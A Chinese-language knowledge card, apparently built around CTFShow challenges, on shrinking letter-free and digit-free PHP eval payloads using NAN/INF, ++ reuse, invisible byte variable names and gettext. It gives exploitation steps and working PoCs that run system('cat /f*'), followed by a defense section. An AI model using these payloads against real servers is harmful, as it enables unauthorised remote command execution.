---
id: web-php-rce-no-alnum-nan-inf-length-compression
title: PHP 无字母数字 payload 长度压缩：NAN/INF 取字母、++ 复用赋值、不可见变量名与 gettext 提取 N
type: scenario
domain: web
path: web/php/rce
technique: php-no-alnum-nan-inf-payload-length-compression
aliases:
- 无字母数字 webshell 长度压缩
- NAN INF 免字母数字
- (0/0) 构造 N
- ++ 复用赋值缩短 payload
- 不可见字符变量名
- gettext _() 取字母
- CTFShow RCE 挑战
tags:
- php
- rce
- eval
- waf-bypass
- no-alnum
- self-increment
- nan
- inf
- gettext
- length-limit
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V793
  verified_at: '2026-11-15T01:58:54+08:00'
  notes: 已对照原文与图01-25核对：NAN/INF/_/_ 生成起点、(0/0)._ 取 N、[].'' 取 Array、''=='$' 取 A、++ 复用赋值、%DE/%DF 不可见变量名、(0/0) 与 gettext _(a/a)[a] 取 N、RCE挑战3 长度 103≤105、挑战4 payload、挑战5 73 字节 payload 与各靶场回显均与原文一致；已修正卡中 gettext 变体 PoC 注释：配套字段应为 %DE=system&_=cat /f*（0xDE 字节字段名），原误写 0=system。原文未给组件版本（靶场 PHP 7.2.34），未设 versions。dedup 与基础自增卡 web-php-rce-no-alnum-self-increment-variable-function（长度≤200 基础构造）和 ctf-web-php-double-eval-xor-backtick-command（异或白名单）均非同链，本卡聚焦长度压缩与特殊起点，新增成立；2 个 skip 复核成立。
---

## 一句话结论

当 `eval` 的字符黑名单同时禁掉字母、数字、`^`、`~`，且对 payload 长度卡到 84/73 字节时，可以用 `0/0`、`1/0`、`_/_` 生成 `NAN`/`INF` 并取首字母 N/I/F，跳过从 A 自增到靠后字母的长链；再用 `++$_` 同时完成自增与赋值、省略 `_` 的引号、把多字符变量名换成 `%DE`/`%DF` 这类不可见字节，甚至在数字全禁时借 gettext 的 `_()` 返回 `NAN` 取到 N，最终把 `$_POST[0]($_POST[1])` 压进 73 字节内完成命令执行。

## 原理

- **NAN/INF 是短字母来源**：PHP 除法 `0/0` 得到 `NAN`（float），`1/0` 得到 `INF`；与字符串拼接后被转成 `"NAN"`/`"INF"`，用 `[0]` 取首字母即得 `N`/`I`。字母全禁时用 `_/_`（两个非数字字符串相除同样按 0 处理）仍能得到 `NAN`。拿到 `N` 后，`T` 只需再自增 6 次（A 到 T 要 19 次），是长度受限场景的关键跳板。
- **`[].''` 与假值下标**：`[]` 转字符串是 `"Array"`，`$_ = [].''` 得到 `Array`；`$_[''=='$']` 里 `''=='$'` 为 false，false 作下标等于 0，等价于 `$_[0]` 取到 `A`，全程不写数字。
- **`++$_` 复用赋值**：`$b = ++$_` 先自增再把新值赋给 `$b`，同时 `$_` 也前进一格；比 `$_++; $b=$_;` 少一个分号和一次 `$_`，是压缩长度的核心手法。
- **省略 `_` 的引号**：PHP 7 中未定义常量会被当作同名字符串，`$a = _ . $b` 与 `$a = '_' . $b` 等价，可省两个引号；PHP 8 对未定义常量抛 `Error`，该技巧退化。
- **不可见字节变量名**：URL 编码的 `%DE`/`%DF` 解码后是 0xDE/0xDF 字节，PHP 变量名允许这些字节；用 `$%DE`、`$%DF` 替代 `$__`、`$_0` 等多字符变量名，每个变量名可省 1–2 字节。
- **gettext `_()` 兜底**：gettext 扩展启用时 `_()` 是 `gettext()` 的别名，`_(%DE/%DE)` 中两个非数字字符串相除得到 `NAN`，`_()` 原样返回该字符串；`[%DE]` 用未定义常量作下标取首字符，得到 `N`，从而在数字也被全禁时解决起点问题。
- **长度账本**：受限 payload 的每一个 `$`、`[`、`]`、`;`、`.`、`+` 都计入长度；优先选择字母距离近的目标函数（`POST` 比 `GET` 更接近 N），复用变量、合并语句、用不可见名，才能从 200 字节级压到 73 字节级。

## 触发条件

- 存在 `eval($code)`/动态执行点，输入来自 POST/GET，长度受限（如 ≤84 或 ≤73 字节）。
- 字符黑名单禁字母、数字、`^`、`~`（异或与取反不可用），但允许 `$`、`_`、`[`、`]`、`+`、`=`、`;`、括号等。
- 目标为 PHP 7.x（未定义常量/非数字字符串语义较宽松）；使用 gettext 变体时需启用 gettext 扩展。
- 可通过 GET/POST 字段传入函数名与命令（字段名可用 `0`、`_` 等短名）。

## 利用步骤

1. 读源码列出黑名单与长度上限，确认 `$ _ [ ] + = ; ( )` 可用、字母数字与 `^~` 不可用。
2. 选字母来源：数字可用时用 `(0/0)._` 后 `[0]` 取 `N`；数字被禁时用 `(_/_._)[0]`；需要 `I`/`F` 时用 `1/0` 的 `INF`。
3. 构造 `_POST`：先取 `_`，从 `N` 自增到 `O`、`P`、`S`、`T`；用 `++$_` 把自增与赋值合并，用无引号的 `_` 拼接。
4. 若长度仍超限，把 `$__`/`$_0` 等变量名替换为 `%DE`/`%DF` 不可见字节（在 POST body 中按 URL 编码发送）。
5. 组合变量函数调用 `$$var[0]($$var[_])`，使实际执行 `$_POST[0]($_POST[_])`；另传 `0=system`、`_=cat /f*` 等字段。
6. 只对 `++` 做 URL 编码（`%2B%2B`），不要整体编码，否则不可见字节与已编码部分会二次解码；用本地 `strlen` 核对编码前长度。
7. 数字全禁且长度极限时，用 `_(%DE/%DE)[%DE]` 取 `N` 作为起点，再按上面步骤拼 `POST`。

## PoC

```text
# 数字可用、长度 ≤84 的 $_POST 构造（文章 CTFShow RCE挑战4 思路）
$%DF=(_/_._)[0];$_=++$%DF;$%DE=_;$%DE.=++$_.$%DF;$_++;$_++;$%DE.=++$_;$%DE.=++$_;$$%DE[0]($$%DE[_]);
# 另传 0=system&_=cat /f*
# 说明：%DE/%DF 为不可见字节变量名，++ 需以 %2B%2B 发送
```

```text
# 数字与字母全禁、长度 ≤73 的 gettext 变体（文章 CTFShow RCE挑战5）
$%DE=_(%DE/%DE)[%DE];$_=%2B%2B$%DE;$%DF=_.%2B%2B$%DE.$_;$%DE%2B%2B;$%DE%2B%2B;$%DF.=%2B%2B$%DE.%2B%2B$%DE;$$%DF[%DE]($$%DF[_]);
# 另传 %DE=system&_=cat /f*（%DE 为 0xDE 字节字段名，与 payload 中 $$%DF[%DE] 对应）
```

```php
// 关键片段语义（本地验证用，非最终 payload）
$_ = (_/_._)[0];        // NAN 的首字母 N
$_1 = ++$_;             // O，且 $_ 变为 O
$__ = _;                // 未定义常量 _ 当作字符串 "_"（PHP 7）
$__ .= ++$_;            // _P
$__ .= $_1;             // _PO
$_++; $_++;             // Q、R
$__ .= ++$_;            // _POS
$__ .= ++$_;            // _POST
$$__[0]($$__[1]);       // $_POST[0]($_POST[1])
```

## 变体与关联

- 基础方法：纯自增构造 `$_GET`/`$_POST` 的完整步骤见 [[web-php-rce-no-alnum-self-increment-variable-function]]；本卡聚焦长度压缩与 NAN/INF/gettext 等起点技巧。
- 异或构造：白名单允许 `^`/`~` 时的短 payload 见 [[ctf-web-php-double-eval-xor-backtick-command]]；字符集与长度条件不同，两卡互补。
- 无参 RCE：不依赖 GET/POST 字段时用 `get_defined_vars()`、`localeconv()`、`getallheaders()` 等，见相关无参卡；本卡依赖外部字段传入函数名与命令。
- 变体：`INF` 取 `I`/`F` 可构造 `include`、`phpinfo` 等；`Array` 首字母 A 可作自增起点；不可见字节可扩展到 0x80–0xFF 任意可用值。
- 边界：PHP 8 对未定义常量、非数字字符串运算更严格，本文 payload 需按版本改写；`disable_functions`、`open_basedir`、gettext 未启用、长度按字节且编码后计算时，成功率下降。

## 检测与防御

- 检测：`eval` 参数出现大量 `$`、`_`、`[]`、`++`/`%2B%2B`、`%DE` 等不可见字节；无字母数字却接近长度上限；同一来源短时间内多个变体探测。
- 防御：禁用 `eval`/`assert`/`create_function`，改用白名单表达式解析器；`disable_functions` 关闭 `system`/`exec`/`shell_exec`/反引号；`open_basedir` 限制文件访问；升级 PHP 8 收紧未定义常量语义。
- 加固：长度限制与字符黑名单都只是提高成本，不能作为安全边界；真正的边界是禁用动态执行与最小权限运行；WAF 可对“短 payload + 高符号密度 + 不可见字节”组合告警。
- 审计：搜索 `eval($_POST`、`eval($_GET`、`assert(` 等模式；代码评审中把“字符黑名单 + 长度限制”识别为高危设计。
